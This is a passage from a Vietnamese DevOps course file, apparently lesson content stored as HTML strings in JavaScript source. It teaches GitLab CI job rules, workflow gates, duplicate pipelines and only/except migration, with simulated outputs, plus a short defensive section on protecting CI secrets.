    ['pipeline nhánh (so commit trước)', names('HEAD~1..HEAD')],
    ['pipeline MR (so với nhánh đích)', names('main...HEAD')],
    ['pipeline theo lịch', null],
  ];
  for (const [kind, changed] of rows) {
    const run = firstMatch(rules, { vars: {}, changed }) ? 'CHẠY' : 'BỎ QUA';
    console.log(&#96;&#36;{kind}: &#36;{changed ? changed.join(', ') : '(không có mốc so =&gt; coi là đã đổi)'} =&gt; smoke &#36;{run}&#96;);
  }
} finally {
  fs.rmSync(dir, { recursive: true, force: true });
}</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — git là thật, cách chọn mốc so sánh theo docs.gitlab.com/ci/jobs/job_rules
nhánh mới đẩy lần đầu: (không có mốc so =&gt; coi là đã đổi) =&gt; smoke CHẠY
pipeline nhánh (so commit trước): docs/ghi-chu.md =&gt; smoke BỎ QUA
pipeline MR (so với nhánh đích): docs/ghi-chu.md, src/server.mjs =&gt; smoke CHẠY
pipeline theo lịch: (không có mốc so =&gt; coi là đã đổi) =&gt; smoke CHẠY</div>
<p>Nhìn dòng 2. Sau lần push thứ hai, pipeline nhánh chỉ thấy tệp ghi chú nên <strong>bỏ qua</strong> smoke. Pipeline xanh, trong khi mã lỗi của lần push trước vẫn nằm trên nhánh. Pipeline MR nhìn toàn bộ khác biệt so với <code>main</code> nên vẫn chạy.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — pipeline xanh vì job quan trọng không hề chạy.</strong> <code>changes</code> trên pipeline nhánh dễ cho kết quả "xanh giả". Cách tránh: kiểm tra trước khi gộp bằng pipeline MR; đưa cả <code>.gitlab-ci.yml</code>, lockfile và script CI vào danh sách; với job không được phép sót (test, quét bảo mật) thì đừng lọc theo tệp.</p></div>
<p>Muốn tự chọn mốc, dùng <code>compare_to</code> (nhánh, tag hoặc commit SHA), đi kèm <code>paths</code>. Đoạn này không chạy trong bài:</p>
<pre><code class="language-yaml">smoke:
  script:
    - ./ci/smoke.sh
  rules:
    - if: $CI_COMMIT_BRANCH
      changes:
        paths:
          - src/**/*
        compare_to: refs/heads/main</code></pre>

<h3>workflow:rules: cổng của cả pipeline</h3>
<p><code>workflow:rules</code> được xét <strong>trước</strong> mọi job, cũng theo kiểu khớp đầu tiên thắng. Không luật nào đúng thì không có pipeline. Ở đây <code>when</code> chỉ nhận <code>always</code> hoặc <code>never</code>. Hệ quả: job viết "chạy cho tag" mà <code>workflow</code> không cho pipeline tag thì job đó không bao giờ chạy.</p>

<h3>Merge request pipeline khác pipeline nhánh thế nào</h3>
<p><strong>Merge request pipeline</strong> là pipeline chạy mỗi khi bạn tạo MR hoặc đẩy thêm vào nhánh nguồn của nó. Muốn có, tệp phải có <code>rules</code> hoặc <code>workflow:rules</code> khớp <code>$CI_PIPELINE_SOURCE == "merge_request_event"</code>. Người kích hoạt cần vai trò Developer trở lên ở project nguồn.</p>
<ul>
<li>Nó chạy trên <strong>nội dung nhánh nguồn</strong>, không gộp sẵn nhánh đích. Khác với GitHub, nơi <code>pull_request</code> chạy trên commit gộp thử (<a href="/courses/github-actions/learn?lessonSlug=ga-1-4-merge-commit">GitHub Actions 1.4</a>). Muốn thử kết quả gộp, GitLab có <em>merged results pipeline</em> (gói Premium và Ultimate).</li>
<li>Nó <strong>không có</strong> <code>CI_COMMIT_BRANCH</code>. Luật <code>if: $CI_COMMIT_BRANCH == "…"</code> không bao giờ đúng trong pipeline MR.</li>
<li>Không có <code>workflow:rules</code> thì job không khai <code>rules</code>/<code>only</code>/<code>except</code> <strong>không được thêm</strong> vào pipeline MR. Có <code>workflow:rules</code> cho phép MR thì job không khai gì cũng vào.</li>
</ul>

<h3>Vì sao một lần push ra hai pipeline</h3>
<p>Nhánh đang có MR mở. Bạn push. Với GitLab, đó là <strong>hai chuyện</strong>: nhánh có commit mới, và MR được cập nhật. Nếu có job đồng ý chạy cho cả hai, bạn được hai pipeline.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">một lần</span><span class="lz-t">git push</span><span class="lz-d">Nhánh feat/a đang là nguồn của một MR mở.</span></div>
<div class="lz-step"><span class="lz-k">ứng viên 1</span><span class="lz-t">pipeline nhánh</span><span class="lz-d">source = push, có CI_COMMIT_BRANCH và CI_OPEN_MERGE_REQUESTS.</span></div>
<div class="lz-step"><span class="lz-k">ứng viên 2</span><span class="lz-t">pipeline MR</span><span class="lz-d">source = merge_request_event, không có CI_COMMIT_BRANCH.</span></div>
<div class="lz-step"><span class="lz-k">cổng</span><span class="lz-t">workflow:rules</span><span class="lz-d">Không có cổng thì cả hai đều lọt nếu có job khớp.</span></div>
</div>
<p>Thủ phạm hay gặp là một luật <code>when</code> không kèm <code>if</code> đứng cuối: nó khớp <em>mọi thứ</em>, kể cả MR. Tệp <code>doi.gitlab-ci.yml</code> muốn nói "đừng lint ban đêm, còn lại thì lint":</p>
<pre><code class="language-yaml">lint:
  script:
    - echo "lint"
  rules:
    - if: $CI_PIPELINE_SOURCE == "schedule"
      when: never
    - when: on_success</code></pre>
<p>Tệp <code>mot.gitlab-ci.yml</code> giữ nguyên job đó, chỉ thêm cổng <code>workflow</code> theo mẫu của tài liệu:</p>
<pre><code class="language-yaml">workflow:
  rules:
    - if: $CI_PIPELINE_SOURCE == "merge_request_event"
    - if: $CI_COMMIT_BRANCH &amp;&amp; $CI_OPEN_MERGE_REQUESTS
      when: never
    - if: $CI_COMMIT_BRANCH

lint:
  script:
    - echo "lint"
  rules:
    - if: $CI_PIPELINE_SOURCE == "schedule"
      when: never
    - when: on_success</code></pre>
<p>Ba dòng của cổng đọc như sau: (1) là sự kiện MR thì cho qua; (2) là pipeline nhánh mà nhánh đã có MR mở thì chặn; (3) pipeline nhánh còn lại thì cho qua.</p>
<pre><code class="language-javascript">// Cùng một job, không có và có workflow:rules.
import fs from 'node:fs';
import yaml from 'js-yaml';
import { report } from './mo-phong.mjs';

console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml/workflow');
for (const file of ['doi.gitlab-ci.yml', 'mot.gitlab-ci.yml']) {
  console.log(&#96;== &#36;{file}&#96;);
  report(yaml.load(fs.readFileSync(new URL(&#96;./&#36;{file}&#96;, import.meta.url), 'utf8')));
}</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml/workflow
== doi.gitlab-ci.yml
push vào main: 1 pipeline
    [nhánh] lint
push nhánh tính năng, chưa có MR: 1 pipeline
    [nhánh] lint
push nhánh đang có MR mở: 2 pipeline
    [nhánh] lint
    [MR] lint
push tag v1.2.0: 1 pipeline
    [tag] lint
lịch chạy đêm trên main: 0 pipeline
== mot.gitlab-ci.yml
push vào main: 1 pipeline
    [nhánh] lint
push nhánh tính năng, chưa có MR: 1 pipeline
    [nhánh] lint
push nhánh đang có MR mở: 1 pipeline
    [MR] lint
push tag v1.2.0: 0 pipeline
lịch chạy đêm trên main: 0 pipeline</div>
<p>Ba điều đọc được. Một: tệp đầu ra 2 pipeline cho nhánh có MR. Hai: thêm cổng thì còn 1. Ba: để ý dòng tag, từ 1 pipeline thành <strong>0</strong>. Mẫu ba dòng không có dòng nào cho tag, vì pipeline tag không có <code>CI_COMMIT_BRANCH</code>.</p>
<p>Theo tài liệu, GitLab còn có cảnh báo <code>Job may allow multiple pipelines to run for a single action</code>. Thấy nó thì thêm <code>workflow:rules</code> hoặc viết lại <code>rules</code>.</p>

<h3>Tệp hoàn chỉnh cho LabFlow</h3>
<p>Ghép mọi thứ lại: một pipeline cho mỗi hành động, test luôn chạy, smoke chạy khi mã đổi, deploy thử bấm tay ở <code>main</code> (mới chỉ in chữ), phát hành theo tag. Lưu thành <code>labflow.gitlab-ci.yml</code>. Cổng có thêm dòng cho tag.</p>
<pre><code class="language-yaml">workflow:
  rules:
    - if: $CI_PIPELINE_SOURCE == "merge_request_event"
    - if: $CI_COMMIT_BRANCH &amp;&amp; $CI_OPEN_MERGE_REQUESTS
      when: never
    - if: $CI_COMMIT_BRANCH
    - if: $CI_COMMIT_TAG

stages: [test, smoke, release]

default:
  image: node:22
  tags: [jgc-lab]

test:
  stage: test
  script:
    - ./ci/test.sh

smoke:
  stage: smoke
  script:
    - ./ci/smoke.sh
  rules:
    - changes:
        - src/**/*
        - ci/**/*
        - package.json
        - .gitlab-ci.yml

deploy-thu:
  stage: release
  script:
    - echo "deploy thu cho $CI_COMMIT_SHORT_SHA"
  rules:
    - if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH &amp;&amp; $CI_PIPELINE_SOURCE == "push"
      when: manual
      allow_failure: true

phat-hanh:
  stage: release
  script:
    - echo "phat hanh $CI_COMMIT_TAG"
  rules:
    - if: $CI_COMMIT_TAG =~ /^v&#92;d+&#92;.&#92;d+&#92;.&#92;d+$/</code></pre>
<p>Job <code>deploy-thu</code> đòi thêm <code>$CI_PIPELINE_SOURCE == "push"</code>. Thiếu điều kiện đó thì pipeline theo lịch trên <code>main</code> cũng có nút deploy, vì nó cũng mang <code>CI_COMMIT_BRANCH</code>.</p>
<pre><code class="language-javascript">// Tệp LabFlow của bài, rồi cùng tệp đó nhưng bỏ dòng cho tag.
import fs from 'node:fs';
import yaml from 'js-yaml';
import { report, EVENTS } from './mo-phong.mjs';

console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml/workflow');
console.log('giả định: mọi lần push đều sửa tệp trong src/');
const config = yaml.load(fs.readFileSync(new URL('./labflow.gitlab-ci.yml', import.meta.url), 'utf8'));
for (const candidates of Object.values(EVENTS))
  for (const [kind, ctx] of candidates) ctx.changed = ['nhánh', 'MR'].includes(kind) ? ['src/dat-phong.mjs'] : null;
console.log('== labflow.gitlab-ci.yml');
report(config);
config.workflow.rules.pop(); // bỏ "- if: $CI_COMMIT_TAG"
console.log('== bỏ dòng "- if: $CI_COMMIT_TAG" khỏi workflow');
report(config, { 'push tag v1.2.0': EVENTS['push tag v1.2.0'] });</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml/workflow
giả định: mọi lần push đều sửa tệp trong src/
== labflow.gitlab-ci.yml
push vào main: 1 pipeline
    [nhánh] test, smoke, deploy-thu (manual)
push nhánh tính năng, chưa có MR: 1 pipeline
    [nhánh] test, smoke
push nhánh đang có MR mở: 1 pipeline
    [MR] test, smoke
push tag v1.2.0: 1 pipeline
    [tag] test, smoke, phat-hanh
lịch chạy đêm trên main: 1 pipeline
    [lịch] test, smoke
== bỏ dòng "- if: $CI_COMMIT_TAG" khỏi workflow
push tag v1.2.0: 0 pipeline</div>
<p>Phần cuối là bài học đắt: bỏ đúng một dòng <code>- if: $CI_COMMIT_TAG</code>, đẩy tag không còn sinh pipeline nào. Job <code>phat-hanh</code> vẫn nằm trong tệp, không có lỗi đỏ, chỉ là không ai phát hành cả.</p>

<h3>only/except: gặp trong dự án cũ</h3>
<p><code>only</code> và <code>except</code> là cách chọn job đời trước. Tài liệu ghi chúng <strong>đã lỗi thời</strong> (deprecated: không nên dùng cho mã mới), vẫn còn chạy để tương thích, và có thể bị gỡ ở một bản lớn sau này. Job không có <code>rules</code>, <code>only</code>, <code>except</code> thì mặc định như <code>only: [branches, tags]</code> (khi tệp cũng không có <code>workflow:rules</code>).</p>
<table>
<thead><tr><th>Cũ</th><th>Mới (<code>rules</code>)</th></tr></thead>
<tbody>
<tr><td><code>only: [main]</code></td><td><code>if: $CI_COMMIT_BRANCH == "main"</code></td></tr>
<tr><td><code>only: [tags]</code></td><td><code>if: $CI_COMMIT_TAG</code></td></tr>
<tr><td><code>only: [merge_requests]</code></td><td><code>if: $CI_PIPELINE_SOURCE == "merge_request_event"</code></td></tr>
<tr><td><code>except: [tags]</code></td><td>một luật <code>if: $CI_COMMIT_TAG</code> + <code>when: never</code> đứng đầu, hoặc chỉ liệt kê trường hợp được chạy</td></tr>
<tr><td><code>only: [schedules]</code></td><td><code>if: $CI_PIPELINE_SOURCE == "schedule"</code></td></tr>
</tbody>
</table>
<p>Đừng đổi bằng mắt. Tệp cũ <code>cu.gitlab-ci.yml</code> và bản viết lại <code>moi.gitlab-ci.yml</code>:</p>
<pre><code class="language-yaml">test:
  script:
    - ./ci/test.sh

smoke:
  script:
    - ./ci/smoke.sh
  except:
    - tags

deploy-thu:
  script:
    - echo "deploy thu"
  only:
    - main</code></pre>
<pre><code class="language-yaml">test:
  script:
    - ./ci/test.sh
  rules:
    - if: $CI_COMMIT_BRANCH
    - if: $CI_COMMIT_TAG

smoke:
  script:
    - ./ci/smoke.sh
  rules:
    - if: $CI_COMMIT_BRANCH

deploy-thu:
  script:
    - echo "deploy thu"
  rules:
    - if: $CI_COMMIT_BRANCH == "main"</code></pre>
<pre><code class="language-javascript">// Bản viết lại có chạy giống tệp cũ không? So từng sự kiện.
import fs from 'node:fs';
import yaml from 'js-yaml';
import { plan, EVENTS } from './mo-phong.mjs';

console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml/deprecated_keywords');
const load = (f) =&gt; yaml.load(fs.readFileSync(new URL(&#96;./&#36;{f}&#96;, import.meta.url), 'utf8'));
const before = load('cu.gitlab-ci.yml');
const after = load('moi.gitlab-ci.yml');
for (const [event, candidates] of Object.entries(EVENTS)) {
  for (const [kind, ctx] of candidates) {
    const a = plan(before, ctx)?.join(', ') ?? '(không có pipeline)';
    const b = plan(after, ctx)?.join(', ') ?? '(không có pipeline)';
    console.log(&#96;&#36;{a === b ? 'GIỐNG' : 'KHÁC '} | &#36;{event} [&#36;{kind}]: &#36;{a}&#96;);
    if (a !== b) console.log(&#96;      | bản mới: &#36;{b}&#96;);
  }
}</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml/deprecated_keywords
GIỐNG | push vào main [nhánh]: test, smoke, deploy-thu
GIỐNG | push nhánh tính năng, chưa có MR [nhánh]: test, smoke
GIỐNG | push nhánh đang có MR mở [nhánh]: test, smoke
GIỐNG | push nhánh đang có MR mở [MR]: (không có pipeline)
GIỐNG | push tag v1.2.0 [tag]: test
GIỐNG | lịch chạy đêm trên main [lịch]: test, smoke, deploy-thu</div>
<p>Sáu dòng "GIỐNG" nghĩa là bản mới giữ nguyên hành vi, trong phạm vi mô hình. Dòng cuối cho thấy một tật cũ được <em>chép nguyên</em>: lịch đêm trên <code>main</code> cũng có <code>deploy-thu</code>. Chuyển cú pháp xong rồi mới sửa hành vi, trong một commit riêng.</p>
<div class="callout warn"><p>Đừng để lẫn job dùng <code>only/except</code> với job dùng <code>rules</code> trong cùng một pipeline: tài liệu khuyên tránh, vì hai kiểu có mặc định khác nhau (nhất là với MR). Chuyển cả tệp một lượt.</p></div>

<h3>Bỏ qua pipeline có chủ ý</h3>
<p>Thêm <code>[ci skip]</code> hoặc <code>[skip ci]</code> vào commit message, hoặc đẩy bằng <code>git push -o ci.skip</code> (Git 2.10 trở lên). Chú ý: <code>-o ci.skip</code> <strong>không</strong> bỏ được pipeline MR. Muốn bỏ pipeline MR, tài liệu bảo ghi <code>[ci skip]</code> vào <em>tiêu đề</em> MR (GitLab 19.7 trở lên; 19.5–19.6 còn sau feature flag, tức công tắc tính năng, được bật sẵn). Bản tự host cũ hơn 19.5 không có cách này. Dùng cho sửa chính tả, đừng dùng để né một job đỏ.</p>

<h3>Góc kẻ xấu: luật chạy job cũng là luật bảo mật</h3>
<div class="callout danger"><p>Pipeline MR dùng nội dung <strong>nhánh nguồn</strong>, trong đó có cả <code>.gitlab-ci.yml</code>. Người viết MR vì thế sửa được chính lệnh sẽ chạy. Đừng giả định "luật của tôi cấm rồi".</p></div>
<p>Mục này và các mục sau dùng hai từ. <strong>protected</strong> = được đánh dấu bảo vệ trong Settings: chỉ người có quyền mới push/merge được; biến và runner protected chỉ phục vụ pipeline của nhánh/tag được bảo vệ (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-4-bien">bài 7.4</a>). <strong>ref</strong> = tên nhánh hoặc tag.</p>
<ul>
<li><strong>Biến không bật Protected là biến ai push nhánh cũng lấy được:</strong> mặc định nó có mặt trong pipeline của mọi nhánh trong project, kể cả khi đã bật Masked. Người push được một nhánh chỉ cần sửa <code>.gitlab-ci.yml</code> để in biến ra hoặc gửi nó đi. Masked chỉ che giá trị trong log, không chặn việc lấy giá trị. Vì vậy bí mật deploy phải đặt <strong>Protected</strong>. Giới hạn theo environment (môi trường đích) nên làm thêm, nhưng đừng coi là đủ: người sửa tệp CI có thể tự khai <code>environment:</code> đó trong job của mình. Chi tiết ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-4-bien">bài 7.4</a>.</li>
<li><strong>Biến và runner protected:</strong> pipeline MR chỉ dùng được chúng khi project cho phép và đủ điều kiện: cả nhánh nguồn lẫn nhánh đích đều protected, người kích hoạt có quyền push/merge vào nhánh đích, hai nhánh cùng một project.</li>
<li><strong>MR từ fork</strong> (bản sao project của người ngoài): pipeline chạy trong project fork, không đụng tài nguyên protected của bạn. Thành viên project gốc có thể chủ động chạy nó ở project gốc, và tài liệu cảnh báo mã trong đó có thể độc hại. Đọc diff, nhất là <code>.gitlab-ci.yml</code> và script, trước khi bấm.</li>
<li><strong>Lọc theo tệp không phải hàng rào:</strong> job quét bí mật chỉ chạy khi <code>src/</code> đổi thì một bí mật để ở <code>docs/</code> lọt qua.</li>
<li><strong>Sự cố thật:</strong> bên GitHub, nhiều dự án nhờ một action của bên thứ ba là <code>tj-actions/changed-files</code> để biết tệp nào đổi. Tháng 3/2025 nó bị chèn mã làm lộ bí mật trong log CI (CVE-2025-30066, advisory GHSA-mrrh-fwg8-r2c3). <code>rules:changes</code> là tính năng có sẵn của GitLab nên bạn không cần mượn mã ngoài cho việc này. Nhưng mọi thứ kéo từ ngoài vào qua <code>include</code> vẫn mang rủi ro tương tự: ghim phiên bản (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-3-tai-su-dung">bài 7.3</a>).</li>
</ul>

<h3>Chạy thử từng bước trên lab của bạn</h3>
<p>Chép <code>labflow.gitlab-ci.yml</code> vào <code>jgc-lab/b64</code>. Rồi đứng trong <code>jgc-lab/labflow</code> gõ các lệnh trong <code>lenh-thu.sh</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# đứng trong jgc-lab/labflow; làm trên nhánh thử, không đụng main
set -euo pipefail
git switch -c thu-rules
cp ../b64/labflow.gitlab-ci.yml .gitlab-ci.yml
git add .gitlab-ci.yml
git commit -m "ci: thu rules va workflow"
git push -u origin thu-rules</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có GitLab và GitLab Runner) — trên máy bạn, cần thấy:</strong> (1) mục Build → Pipelines có một pipeline của nhánh <code>thu-rules</code> gồm <code>test</code> và <code>smoke</code>, không có <code>deploy-thu</code> (không phải <code>main</code>) hay <code>phat-hanh</code> (không phải tag). (2) Mở một MR từ <code>thu-rules</code> vào <code>main</code>: xuất hiện thêm một pipeline có nhãn merge request. (3) Sửa một tệp ghi chú, push lần nữa (lệnh ngay dưới khung này): chỉ <strong>một</strong> pipeline mới, loại merge request, và <code>smoke</code> vẫn có mặt vì <code>.gitlab-ci.yml</code> khác với <code>main</code>. <strong>Đạt khi:</strong> lần push ở bước 3 sinh đúng một pipeline.</p></div>
<p>Lệnh cho bước (3), gõ trong <code>jgc-lab/labflow</code> khi đang ở nhánh <code>thu-rules</code>:</p>
<pre><code class="language-bash">echo "ghi chu" &gt;&gt; ghi-chu.md &amp;&amp; git add ghi-chu.md &amp;&amp; git commit -m "docs: ghi chu" &amp;&amp; git push</code></pre>
<p>Dọn: đóng MR (đừng gộp), rồi <code>git switch main</code>. Muốn xoá nhánh thử: <code>git branch -D thu-rules</code> và <code>git push origin --delete thu-rules</code>.</p>

<h3>cuongthai.com: có cần mấy luật này không</h3>
<p>Hiện GitHub Actions của cuongthai.com chỉ chạy lint và typecheck, còn deploy là một script chạy tay (<code>deploy-nha.sh</code>). Có một chuyện thật đáng nhớ: ngày 03/07/2026, hai quy trình deploy cùng tự chạy khi push lên <code>main</code> và đua nhau, khiến feed trả lỗi 500 vì schema CSDL đi sau ảnh mới. Đó không phải pipeline đôi của GitLab, nhưng cùng một câu hỏi phải hỏi trước khi bật tự động: <strong>một hành động của tôi khởi động bao nhiêu thứ?</strong></p>
<p>Dự án một người, vài phút CI mỗi lần: một cổng <code>workflow</code> ngắn là đủ, chưa cần lọc <code>changes</code>. Lọc theo tệp chỉ đáng khi repo chứa nhiều phần độc lập (frontend, backend) hoặc job tốn nhiều thời gian và hàng đợi runner đã thành vấn đề.</p>

<h3>Ở công ty làm thế nào</h3>
<ul>
<li><code>.gitlab-ci.yml</code> nằm trong repo và được review như mã. Thay đổi <code>rules</code> của job deploy được xem kỹ hơn cả.</li>
<li>Khối <code>workflow:rules</code> thường là chuẩn chung của đội, đặt trong tệp mẫu và kéo vào bằng <code>include</code>. Mở tệp được include trước khi kết luận "job này tự nhiên biến mất".</li>
<li>Deploy production có điều kiện hẹp (nhánh hoặc tag được bảo vệ) và duyệt tay (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-2-environments">bài 8.2</a>).</li>
<li>Việc intern hay được giao: "pipeline chạy hai lần", "job không chạy trên MR", "chuyển <code>only/except</code> sang <code>rules</code>". Bước đầu tiên luôn là ghi ra: sự kiện nào, ba biến <code>CI_PIPELINE_SOURCE</code>, <code>CI_COMMIT_BRANCH</code>, <code>CI_COMMIT_TAG</code> có giá trị gì, rồi dò từng luật từ trên xuống.</li>
<li>Trước khi gộp thay đổi luật, thử trên một nhánh và đủ bốn đường: push nhánh, MR, push <code>main</code>, push tag.</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<p><strong>Intern/fresher — "<code>rules</code> được xét thế nào?"</strong> Trả lời mẫu: từ trên xuống, luật khớp đầu tiên quyết định; <code>when: never</code> loại job; không luật nào khớp thì job không được thêm; trong một luật thì <code>if</code> và <code>changes</code> phải cùng đúng. <em>Hỏi tiếp:</em> "Vì sao thứ tự quan trọng?" (luật rộng đứng trước sẽ nuốt luật hẹp). <em>Lỗi hay gặp:</em> nghĩ mọi luật đúng đều được cộng lại.</p>
<p><strong>Fresher — "Vì sao một push ra hai pipeline, sửa sao?"</strong> Trả lời mẫu: nhánh có MR mở nên push là cả cập nhật nhánh lẫn cập nhật MR; có job khớp cả hai; thêm <code>workflow:rules</code> chặn pipeline nhánh khi <code>CI_OPEN_MERGE_REQUESTS</code> có giá trị. <em>Hỏi tiếp:</em> "Áp mẫu đó xong thì mất gì?" (pipeline tag, nếu không thêm dòng cho tag). <em>Lỗi hay gặp:</em> xoá pipeline thừa bằng tay mỗi lần.</p>
<p><strong>1–2 năm — "Job lọc bằng <code>changes</code> khi nào chạy ngoài ý muốn, khi nào bỏ sót?"</strong> Trả lời mẫu: nhánh mới, tag, lịch không có mốc so nên luôn đúng; pipeline nhánh so với đầu nhánh trước lần push này nên có thể sót thay đổi của lần push trước; pipeline MR so với nhánh đích. <em>Hỏi tiếp:</em> "Job quét bảo mật có nên lọc không?" (không nên nếu không có lần quét toàn bộ bù lại). <em>Lỗi hay gặp:</em> tưởng <code>changes</code> luôn so với <code>main</code>.</p>
<p><strong>3+ năm — "Thiết kế luật chạy cho một repo có deploy production và nhận MR từ ngoài."</strong> Trả lời mẫu: một cổng <code>workflow</code> chung; job test không cần bí mật chạy cho MR; deploy chỉ từ ref protected, biến và runner protected, có duyệt; MR từ fork được đọc diff trước khi chạy ở project gốc; luật dùng chung có phiên bản. <em>Hỏi tiếp:</em> "Vì sao <code>rules</code> không đủ để bảo vệ bí mật?" (người viết MR sửa được tệp CI; hàng rào thật là biến protected và quyền). <em>Lỗi hay gặp:</em> coi <code>if: $CI_COMMIT_BRANCH == "main"</code> là kiểm soát truy cập.</p>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Trong <code>jgc-lab/b64</code>, lưu <code>mo-phong.mjs</code>, <code>vi-du-rules.gitlab-ci.yml</code>, <code>01-luat.mjs</code>; chạy <code>node 01-luat.mjs</code>.</li>
<li>Đảo luật 1 và luật 2 trong <code>vi-du-rules.gitlab-ci.yml</code>, đoán dòng nào đổi, rồi chạy lại.</li>
<li>Lưu <code>doi.gitlab-ci.yml</code>, <code>mot.gitlab-ci.yml</code>, <code>02-pipeline-doi.mjs</code>; chạy. Thêm <code>- if: $CI_COMMIT_TAG</code> vào cuối cổng trong <code>mot.gitlab-ci.yml</code> và chạy lại.</li>
<li>Nếu có runner đang chạy: làm phần "Chạy thử từng bước" trên project <code>labflow</code>.</li>
</ol>
<p><strong>Đạt khi:</strong> ở bước 2, dòng "lịch đêm trên main" đổi thành <code>luật 1 khớp =&gt; có job, when: manual</code>; ở bước 3, dòng "push tag v1.2.0" của <code>mot.gitlab-ci.yml</code> đổi từ 0 thành 1 pipeline.</p></div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">rules (luật chạy job)</span><span class="v">Danh sách điều kiện của một job, luật khớp đầu tiên thắng.</span></div>
<div class="kv"><span class="k">workflow:rules (luật tạo pipeline)</span><span class="v">Cổng quyết định có tạo pipeline hay không.</span></div>
<div class="kv"><span class="k">Merge request — MR (yêu cầu gộp)</span><span class="v">Đề nghị gộp một nhánh vào nhánh khác, có chỗ để review.</span></div>
<div class="kv"><span class="k">Merge request pipeline (pipeline của MR)</span><span class="v">Pipeline chạy khi MR được tạo hoặc cập nhật.</span></div>
<div class="kv"><span class="k">Duplicate pipeline (pipeline đôi)</span><span class="v">Một lần push sinh cả pipeline nhánh lẫn pipeline MR.</span></div>
<div class="kv"><span class="k">changes (tệp thay đổi)</span><span class="v">Điều kiện theo đường dẫn, tính so với một mốc.</span></div>
<div class="kv"><span class="k">Deprecated (đã lỗi thời)</span><span class="v">Còn chạy nhưng không nên dùng cho mã mới, như only/except.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li><code>workflow:rules</code> quyết định có pipeline không, <code>rules</code> quyết định job nào có mặt; cả hai xét lúc tạo pipeline.</li>
<li>Luật khớp đầu tiên thắng, không khớp thì job biến mất mà không báo đỏ.</li>
<li>Pipeline MR không có <code>CI_COMMIT_BRANCH</code> và chạy trên nội dung nhánh nguồn.</li>
<li>Pipeline đôi được chặn bằng cổng <code>CI_OPEN_MERGE_REQUESTS</code>, nhớ thêm dòng cho tag.</li>
<li><code>changes</code> chỉ có nghĩa khi bạn biết nó so với mốc nào; với tag, lịch, nhánh mới thì luôn đúng.</li>
<li><code>only/except</code> đã lỗi thời: chuyển cả tệp một lượt và so hành vi trước khi sửa thêm.</li>
</ul>

<a class="link-card" href="https://docs.gitlab.com/ci/jobs/job_rules/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">GitLab Docs — Specify when jobs run with rules</span><span class="lc-sub">Cú pháp if, changes, exists và cách tránh pipeline đôi.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/yaml/workflow/" target="_blank" rel="noopener">
  <span class="lc-ico">🚦</span>
  <span class="lc-body"><span class="lc-title">GitLab Docs — workflow</span><span class="lc-sub">Mẫu chuyển giữa pipeline nhánh và pipeline MR.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/pipelines/merge_request_pipelines/" target="_blank" rel="noopener">
  <span class="lc-ico">🔀</span>
  <span class="lc-body"><span class="lc-title">GitLab Docs — Merge request pipelines</span><span class="lc-sub">Điều kiện, MR từ fork, tài nguyên protected.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/yaml/deprecated_keywords/" target="_blank" rel="noopener">
  <span class="lc-ico">🗃️</span>
  <span class="lc-body"><span class="lc-title">GitLab Docs — Deprecated keywords</span><span class="lc-sub">only/except: trạng thái và hành vi cũ.</span></span>
</a>
<a class="link-card" href="https://github.com/advisories/GHSA-mrrh-fwg8-r2c3" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
  <span class="lc-body"><span class="lc-title">GitHub Advisory — tj-actions/changed-files (CVE-2025-30066)</span><span class="lc-sub">Sự cố chuỗi cung ứng ở một công cụ dò tệp thay đổi.</span></span>
</a>
</div>
`,
    },
    {
      title: "6.5 — 🧪 Lab 6: A GitLab pipeline that tells the truth|||6.5 — 🧪 Lab 6: Pipeline GitLab biết nói thật",
      slug: "jgc-6-5-lab",
      type: "EXERCISE",
      isFreePreview: true,
      description: "Sửa một .gitlab-ci.yml bàn giao cho LabFlow (pipeline đôi, job kẹt, xanh giả, deploy lọt lịch đêm), chấm thang 10, đưa lên GitLab và làm Mốc dự án 6.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 6 · Lesson 6.5 · Lab and Project Milestone 6</span>
<h2>A GitLab pipeline is only trustworthy when broken code turns it red and one push creates one pipeline</h2>
<p class="lead">This lab turns all of Chapter 6 into one real task. You take over the <code>.gitlab-ci.yml</code> a former teammate wrote for LabFlow, see exactly where it lies, fix it, and grade it with a program out of 10. Then you push it to your own GitLab and do Project Milestone 6.</p>
<p><strong>Before you start:</strong> the lab built in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lesson 0.1</a> (folder <code>jgc-lab</code> with <code>labflow</code> and <code>js-yaml</code> installed, a library that reads YAML files), Node 22 or later, bash and curl. Local grading needs neither Docker nor GitLab. On Windows, work inside WSL (Linux running inside Windows).</p>
